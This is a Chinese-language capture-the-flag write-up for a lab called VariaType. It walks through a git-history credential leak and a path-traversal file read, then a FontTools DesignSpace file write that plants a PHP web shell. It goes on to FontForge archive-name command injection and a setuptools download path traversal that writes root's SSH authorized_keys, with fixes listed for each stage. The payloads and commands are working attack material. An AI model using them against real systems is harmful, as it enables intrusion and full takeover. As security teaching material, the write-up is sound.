# VariaType — Writeup

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与应用结构

VariaType 是一家字体工程工作室。公开站点提供 variable-font 生成服务，客户门户负责登录、查看项目交付和下载字体文件。两个入口由同一台 Nginx 提供服务，但分别使用不同的虚拟主机。

- http://variatype.test/：公开字体工作室与生成工具。
- http://portal.variatype.test/：客户验证门户。
- TCP/80：HTTP；TCP/22：OpenSSH。

将两个主机名都解析到靶机地址。初始阶段只需要通过 HTTP 访问业务；SSH 是后续本地账户和系统管理阶段的远程验证入口。

这是一个单目标 Debian 12 环境。Flask 负责公开生成服务，PHP-FPM 负责客户门户。两个应用共享交付目录，因此生成结果可以在客户门户中查看和下载。普通业务层是依据公开页面和已知行为独立重建的；第三方漏洞组件使用真实上游实现，不以模拟程序替代。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-foothold -->
## 从公开业务到 Web 执行上下文

### 识别两个 Web 入口

先确认对外服务，再通过 Host header 区分两个虚拟主机：

~~~bash
$ nmap -sC -sV -p 22,80 <TARGET_IP>
22/tcp open  ssh
80/tcp open  http

$ curl -i -H 'Host: portal.variatype.test' http://<TARGET_IP>/
HTTP/1.1 200 OK
...
<title>Internal Validation Portal</title>
~~~

主站提供 variable-font generator；客户门户则提供登录、交付列表和文件下载。两者的业务关系比页面外观更重要：生成服务的输出会进入门户使用的交付目录。

### 从公开 Git 元数据恢复门户凭据

门户 Web 根目录没有禁止访问 Git 元数据。可以直接克隆公开仓库并检查认证文件的提交历史：

~~~bash
$ git clone http://portal.variatype.test/.git portal-source
$ git -C portal-source log --format=%s --all -- auth.php
fix: move portal credentials to protected configuration
feat: add gitbot validation account
feat: initial validation portal

$ git -C portal-source log --all -p -- auth.php
+    'gitbot' => 'MossyHarborSilverJuniperOrbitQuartz'
~~~

这里泄露的是历史提交中的旧凭据。当前版本的 auth.php 已经改为从文档根目录之外加载 bcrypt 密码哈希；因此，检查当前工作树与检查 Git 历史会得到不同结果。Git 对象不会因为后续提交删除了明文凭据就自动消失。文件读取漏洞仍处于 PHP-FPM 的权限范围内，因此该哈希文件本身也可能被读取；哈希不是明文密码，本 Lab 使用高熵口令，不能把它当作可直接登录的凭据。

使用历史记录中的凭据登录门户：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
  -d 'username=gitbot&password=MossyHarborSilverJuniperOrbitQuartz' \
  http://portal.variatype.test/
HTTP/1.1 302 Found
Location: /dashboard.php
~~~

登录后可以访问交付列表和文件下载功能。

### 文件下载处理中的路径边界

门户下载处理程序对用户提交的文件名执行一次字符串替换，然后将结果拼接到交付目录：

~~~php
$file = $_GET['f'] ?? '';
$file = str_replace('../', '', $file);
$filepath = __DIR__ . '/files/' . $file;
~~~

这不是路径规范化。相邻的点和斜杠可以在一次替换后重新形成目录跳转片段：

~~~bash
$ php -r '$p="....//"; echo str_replace("../", "", $p), PHP_EOL;'
../
~~~

因此，经过认证的下载功能不仅能访问交付文件，也可能读取 Web 进程有权限读取的其他文件。可先读取 Nginx 虚拟主机配置，确认门户文档根目录和 PHP 处理方式，再读取 Flask 应用源码，了解生成服务如何处理 DesignSpace 文件。

例如，下面的路径可用于读取 Flask 源码：

~~~bash
$ curl -sS -b cookies.txt --get \
  --data-urlencode 'f=....//....//....//....//....//opt/variatype/app.py' \
  http://portal.variatype.test/download.php
~~~

应用源码显示，上传处理程序会调用 FontTools 的 varLib CLI 处理 DesignSpace 文件，并把生成结果放入门户可访问的共享目录。

### FontTools 的任意文件写入

DesignSpace 是描述可变字体轴、源字体和输出文件的 XML 格式。应用把用户提交的 DesignSpace 交给 FontTools 4.50.0 的 varLib CLI。该版本的输出逻辑会读取 variable-font 的 filename，并将它与输出目录组合：

~~~python
filename = vf.filename if vf.filename is not None else vf.name + ".{ext}"
vf_name_to_output_path[vf.name] = os.path.join(output_dir, filename)
...
vf.save(output_path)
~~~

这里缺少对最终路径的目录约束。若 filename 是绝对路径，POSIX 的 os.path.join 会忽略前面的 output_dir；输出文件便可能离开临时工作目录。与此同时，DesignSpace 中的 labelname 内容会进入生成字体的名称数据。CVE-2025-66034 将这类 filename 处理和 XML 内容注入组合为任意文件写入问题。

本 Lab 中 Flask 进程以 variatype 身份运行，并且属于 www-data 组；门户交付目录允许该组写入。因而，攻击者可控制输出位置和输出内容，把生成结果写入门户文档根目录，并让 PHP-FPM 将其作为 PHP 文件处理。

测试所用 DesignSpace 的关键结构如下。为便于阅读，下面保留了实际测试使用的输出路径和 labelname 内容：

~~~xml
<variable-font name="VariaType"
               filename="/var/www/portal.variatype.test/public/variatype-shell.php">
  <axis-subsets>
    <axis-subset name="Weight"/>
  </axis-subsets>
</variable-font>

<labelname xml:lang="en"><![CDATA[
VariaType output: <?php echo shell_exec($_REQUEST["cmd"]);?>]]]]><![CDATA[>]]></labelname>
~~~

正常上传仍然使用真实的 TTF/OTF master fonts 和真实 FontTools 构建流程；漏洞来自 DesignSpace 元数据对输出路径和输出内容的控制，而不是一个测试专用上传接口。

生成文件通过门户虚拟主机交给 PHP-FPM 处理。执行身份可通过普通系统身份命令确认：

~~~bash
$ curl -sS -d 'cmd=id' http://portal.variatype.test/variatype-shell.php
VariaType output: uid=33(www-data) gid=33(www-data) groups=33(www-data)
~~~

因此，本阶段的知识问答答案是 PHP 请求处理进程的操作系统账户：www-data。注意它与 Flask 生成服务使用的 variatype 身份、以及门户中的 gitbot 业务账户都不是同一个身份。

**修复方式：** 升级到 FontTools 4.60.2 或更新版本；对 DesignSpace 中的输出文件名执行规范化，并在写入前验证最终路径仍位于专用工作目录中；拒绝绝对路径、目录跳转和符号链接逃逸。生成的字体文件应存放在不可执行的独立目录，不应让 Web 服务账户对 PHP 文档根目录拥有写权限。

参考：FontTools 官方安全公告 [GHSA-768j-98cg-p3fv / CVE-2025-66034](https://github.com/fonttools/fonttools/security/advisories/GHSA-768j-98cg-p3fv)。
<!-- TTP-WRITEUP:STAGE:END web-foothold -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 从 Web 服务账户到字体验证操作员 Steve

### 确认后台任务的运行身份

获得 Web 服务执行上下文后，继续检查客户提交文件的处理流程。靶机通过 Cron 定期运行字体验证脚本：

~~~bash
$ cat /etc/cron.d/variatype
*/2 * * * * steve /home/steve/bin/process_client_submissions.sh >/dev/null 2>&1
~~~

任务以 steve 身份运行，处理目录与门户共享。脚本会检查外层提交文件的扩展名和文件名字符，但它没有对归档内部成员名称实施同等的验证。正常生成的字体交付文件与待验证的客户提交文件使用不同的文件命名约定，避免后台任务误处理已经生成的交付结果。

### FontForge 归档处理中的命令注入

后台任务使用 FontForge 打开客户提交的字体或归档。靶机固定使用 FontForge 20230101。该版本的归档处理代码在列出归档内容和提取目标成员时，会把归档路径、成员名称等数据拼接进 shell 命令字符串，再通过 system() 执行。

外层归档名称的字符白名单并不能保护归档内部成员名称。内部成员名称属于不可信输入；当它被拼接进 shell 命令时，命令替换等 shell 语法会被解释。攻击者只需让一个符合外层命名规则的客户归档进入共享目录，后台任务就会在 steve 身份下处理它。

可以用一个只用于说明边界的成员名称观察这个问题：

~~~text
$(id -un).ttf
~~~

关键在于：外层文件名是正常的 client-*.zip，而命令语法位于归档内部成员名称中。处理任务没有对这个内部名称做安全的参数传递或 shell 转义。

CVE-2024-25082 描述了 FontForge 通过精心构造的归档或压缩文件触发命令注入的问题。上游修复将 shell 字符串调用改为使用 GLib 的 g_spawn_sync / g_spawn_async 参数数组执行，避免 shell 重新解释输入。

取得 Steve 的命令执行上下文后，读取该账户的 Flag：

~~~bash
$ id
uid=1000(steve) gid=1000(steve) groups=1000(steve),33(www-data)

$ cat /home/steve/user.txt
TTP{<USER_FLAG>}
~~~

**修复方式：** 升级到包含 CVE-2024-25082 修复的 FontForge 版本；归档处理必须使用参数数组调用外部程序，不要把归档路径或成员名称拼接进 shell 命令。还应验证归档成员路径，拒绝绝对路径、目录跳转、特殊文件和不符合业务预期的成员。后台处理任务应使用权限受限的专用身份，并避免与可被 Web 服务账户写入的目录共享可执行内容。

参考： [CVE-2024-25082](https://www.cve.org/CVERecord?id=CVE-2024-25082)；FontForge 上游修复 [PR #5367](https://github.com/fontforge/fontforge/pull/5367)。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 从 Steve 到 Root

### 检查高权限维护功能

以 steve 身份检查 sudo 授权：

~~~bash
$ sudo -l
User steve may run the following commands on variatype:
    (root) NOPASSWD: /usr/bin/python3 /opt/font-tools/install_validator.py *
~~~

该维护工具允许操作员从 HTTP/HTTPS URL 安装字体验证插件。需要注意，sudo 调用的是系统 Python，而不是 Flask 使用的虚拟环境：

~~~bash
$ /usr/bin/python3 -c 'import setuptools; print(setuptools.__version__, setuptools.__file__)'
78.1.0 /usr/local/lib/python3.11/dist-packages/setuptools/__init__.py
~~~

因此，应检查 /usr/bin/python3 实际导入的 setuptools 版本和模块路径，不能只查看 Flask 的 requirements 文件。

### setuptools PackageIndex 下载路径穿越

插件安装器调用 setuptools 的 PackageIndex.download：

~~~python
index = PackageIndex()
downloaded_path = index.download(plugin_url, PLUGIN_DIR)
~~~

靶机使用 setuptools 78.1.0。其 PackageIndex 下载逻辑从 URL 中解析文件名；egg_info_for_url 会对 URL 路径片段执行 URL 解码，随后将文件名与插件目录组合：

~~~python
name, _fragment = egg_info_for_url(url)
...
filename = os.path.join(tmpdir, name)
~~~

这里的问题是，下载器没有保证解码后的 name 仍然是插件目录下的相对路径。URL 中编码的路径分隔符在前面的 URL 检查阶段看起来只是普通字符；解码后却可能变成以斜杠开头的绝对路径。POSIX 下，os.path.join(tmpdir, absolute_path) 会直接返回 absolute_path，丢弃前面的 tmpdir。

插件安装器虽然限制了 URL scheme 和斜杠数量，但没有在 URL 解码后验证目标文件的规范化路径。由于 steve 可以通过 sudo 以 root 身份运行该安装器，任意文件写入就继承了 root 权限。

CVE-2025-47273 正是 setuptools PackageIndex.download 中的路径穿越问题，修复版本为 78.1.1。靶机将一个攻击者可访问的 HTTP URL 作为下载源；返回内容可以是攻击者生成的 SSH 公钥。把 URL 的最后一个路径片段编码为绝对路径后，下载器会把文件写到 Root 的 SSH authorized_keys 文件，而不是插件目录。

完成文件写入后，使用对应私钥通过 SSH 验证 Root 权限：

~~~bash
$ ssh -i id_ed25519 root@<TARGET_IP>
# id
uid=0(root) gid=0(root) groups=0(root)

# cat /root/root.txt
TTP{<ROOT_FLAG>}
~~~

**修复方式：** 升级到 setuptools 78.1.1 或更新版本，并避免使用存在路径处理缺陷的 PackageIndex API。下载器应在 URL 解码后提取文件名，对目标路径执行规范化，并验证 realpath 仍位于允许的插件目录内。更重要的是，远程下载和插件安装不应以 root 身份运行；如确需高权限操作，应将下载、校验和安装拆分，并对来源、文件类型及目标路径实施严格限制。

参考：setuptools 官方安全公告 [GHSA-5rjg-fvgr-3xxf / CVE-2025-47273](https://github.com/pypa/setuptools/security/advisories/GHSA-5rjg-fvgr-3xxf)。
<!-- TTP-WRITEUP:STAGE:END root-flag -->

## 上游组件与修复版本对照

| 组件 | 靶机版本 | 漏洞编号 | 修复版本或上游修复 |
|---|---|---|---|
| FontTools | 4.50.0 | CVE-2025-66034 | 4.60.2 |
| FontForge | 20230101，固定上游提交 | CVE-2024-25082 | 上游 PR #5367 |
| setuptools | 78.1.0 | CVE-2025-47273 | 78.1.1 |

Portal 的 Git 元数据暴露、单次字符串替换路径穿越以及服务目录权限属于本 Lab 重建业务中的配置与实现问题，不应误标为上述第三方组件 CVE。

本 Lab 的 Flask/PHP 普通业务代码依据公开页面、路由和技术分析重建；原始私有 Flask 源码不可得。FontTools、FontForge 与 setuptools 则使用真实上游受影响版本。版本 Manifest、镜像内 Flag 种子和 Challenge 答案必须保持一致。